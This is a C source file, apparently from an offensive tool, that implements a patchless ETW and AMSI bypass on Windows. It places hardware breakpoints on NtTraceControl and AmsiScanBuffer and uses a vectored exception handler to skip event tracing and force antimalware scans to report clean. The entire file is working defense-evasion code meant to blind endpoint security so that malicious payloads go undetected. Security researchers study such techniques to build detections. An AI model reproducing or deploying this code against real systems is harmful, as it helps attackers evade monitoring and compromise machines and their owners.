// evasion_etw_amsi.c — Patchless ETW/AMSI Bypass
// Source: https://github.com/TheEnergyStory/PatchlessEtwAndAmsiBypass
// License: BSD-3-Clause
#include "global.h"

#if defined(ENABLE_ETW_BYPASS) || defined(ENABLE_AMSI_BYPASS)

PVOID g_pNtTraceControl = NULL;
PVOID g_pAmsiScanBuffer = NULL;

static ULONG VehHandler(PEXCEPTION_POINTERS pExInfo) {
    if (pExInfo->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP)
        return EXCEPTION_CONTINUE_SEARCH;

    PVOID addr = pExInfo->ExceptionRecord->ExceptionAddress;
    PCONTEXT ctx = pExInfo->ContextRecord;

#ifdef ENABLE_ETW_BYPASS
    if (addr == g_pNtTraceControl) {
        DebugLog("[ETW] VEH: Intercepted NtTraceControl -> skipping (RIP = return addr)");
        ULONG_PTR ret = *(ULONG_PTR*)ctx->Rsp;
        ctx->Rip = ret;
        ctx->Rsp += 8;
        return EXCEPTION_CONTINUE_EXECUTION;
    }
#endif

#ifdef ENABLE_AMSI_BYPASS
    if (addr == g_pAmsiScanBuffer) {
        DebugLog("[AMSI] VEH: Intercepted AmsiScanBuffer -> result=CLEAN, return S_OK");
        PULONG pResult = *(PULONG*)(ctx->Rsp + 48);
        *pResult = 0;
        ULONG_PTR ret = *(ULONG_PTR*)ctx->Rsp;
        ctx->Rip = ret;
        ctx->Rsp += 8;
        ctx->Rax = S_OK;
        return EXCEPTION_CONTINUE_EXECUTION;
    }
#endif

    return EXCEPTION_CONTINUE_SEARCH;
}

BOOL SetupPatchlessBypass(BOOL bEtw, BOOL bAmsi) {
    DebugLog("[Bypass] --- SetupPatchlessBypass ---");
    DebugLog("[Bypass]   Technique: Hardware Breakpoints (Dr0/Dr1/Dr7) + VEH");

    HMODULE hNtDll = GetModuleHandleA("ntdll.dll");
    if (!hNtDll) {
        DebugLog("[Bypass]   FAILED: GetModuleHandle(ntdll.dll)");
        return FALSE;
    }
    DebugLog("[Bypass]   ntdll.dll base address acquired");

    DebugLog("[Bypass]   AddVectoredExceptionHandler(1, VehHandler)...");
    PVOID pHandler = AddVectoredExceptionHandler(1, (PVECTORED_EXCEPTION_HANDLER)VehHandler);
    if (!pHandler) { DebugLog("[Bypass]   FAILED: VEH register"); return FALSE; }
    DebugLog("[Bypass]   VEH registered (priority=1, first handler)");

    DebugLog("[Bypass]   GetThreadContext(CONTEXT_DEBUG_REGISTERS)...");
    CONTEXT ctx = { .ContextFlags = CONTEXT_DEBUG_REGISTERS };
    if (!GetThreadContext(GetCurrentThread(), &ctx)) {
        DebugLog("[Bypass]   FAILED: GetThreadContext");
        return FALSE;
    }
    DebugLog("[Bypass]   Debug registers read OK");

    ctx.Dr0 = 0; ctx.Dr1 = 0; ctx.Dr7 = 0;

#ifdef ENABLE_ETW_BYPASS
    if (bEtw) {
        DebugLog("[Bypass]   Resolving NtTraceControl in ntdll...");
        g_pNtTraceControl = GetProcAddress(hNtDll, "NtTraceControl");
        if (!g_pNtTraceControl) {
            DebugLog("[Bypass]   FAILED: NtTraceControl not found");
            return FALSE;
        }
        CHAR msg[128];
        _snprintf_s(msg, sizeof(msg), _TRUNCATE,
            "[Bypass]   Dr0 = 0x%llX (NtTraceControl)", (unsigned long long)(ULONG_PTR)g_pNtTraceControl);
        DebugLog(msg);
        ctx.Dr0 = (ULONG_PTR)g_pNtTraceControl;
        ctx.Dr7 |= 0x1;
    }
#endif

#ifdef ENABLE_AMSI_BYPASS
    if (bAmsi) {
        DebugLog("[Bypass]   LoadLibrary(amsi.dll)...");
        HMODULE hAmsi = LoadLibraryA("amsi.dll");
        if (!hAmsi) {
            DebugLog("[Bypass]   FAILED: LoadLibrary(amsi.dll)");
            return FALSE;
        }
        DebugLog("[Bypass]   amsi.dll loaded, resolving AmsiScanBuffer...");
        g_pAmsiScanBuffer = GetProcAddress(hAmsi, "AmsiScanBuffer");
        if (!g_pAmsiScanBuffer) {
            DebugLog("[Bypass]   FAILED: AmsiScanBuffer not found");
            return FALSE;
        }
        CHAR msg[128];
        _snprintf_s(msg, sizeof(msg), _TRUNCATE,
            "[Bypass]   Dr1 = 0x%llX (AmsiScanBuffer)", (unsigned long long)(ULONG_PTR)g_pAmsiScanBuffer);
        DebugLog(msg);
        ctx.Dr1 = (ULONG_PTR)g_pAmsiScanBuffer;
        ctx.Dr7 |= 0x4;
    }
#endif

    CHAR dr7Msg[128];
    _snprintf_s(dr7Msg, sizeof(dr7Msg), _TRUNCATE,
        "[Bypass]   Dr7 = 0x%llX (enable mask)", (unsigned long long)ctx.Dr7);
    DebugLog(dr7Msg);

    DebugLog("[Bypass]   Resolving NtContinue in ntdll...");
    PFN_NtContinue pfnNtContinue = (PFN_NtContinue)GetProcAddress(hNtDll, "NtContinue");
    if (!pfnNtContinue) {
        DebugLog("[Bypass]   FAILED: NtContinue not found");
        return FALSE;
    }
    DebugLog("[Bypass]   Calling NtContinue(&ctx, FALSE) to apply debug registers...");

    NTSTATUS status = pfnNtContinue(&ctx, FALSE);
    CHAR statusMsg[128];
    _snprintf_s(statusMsg, sizeof(statusMsg), _TRUNCATE,
        "[Bypass]   NtContinue returned 0x%08X (%s)",
        (unsigned)status, status == 0 ? "SUCCESS" : "FAILED");
    DebugLog(statusMsg);
    DebugLog("[Bypass] --- SetupPatchlessBypass DONE ---");
    return (status == 0);
}

#endif
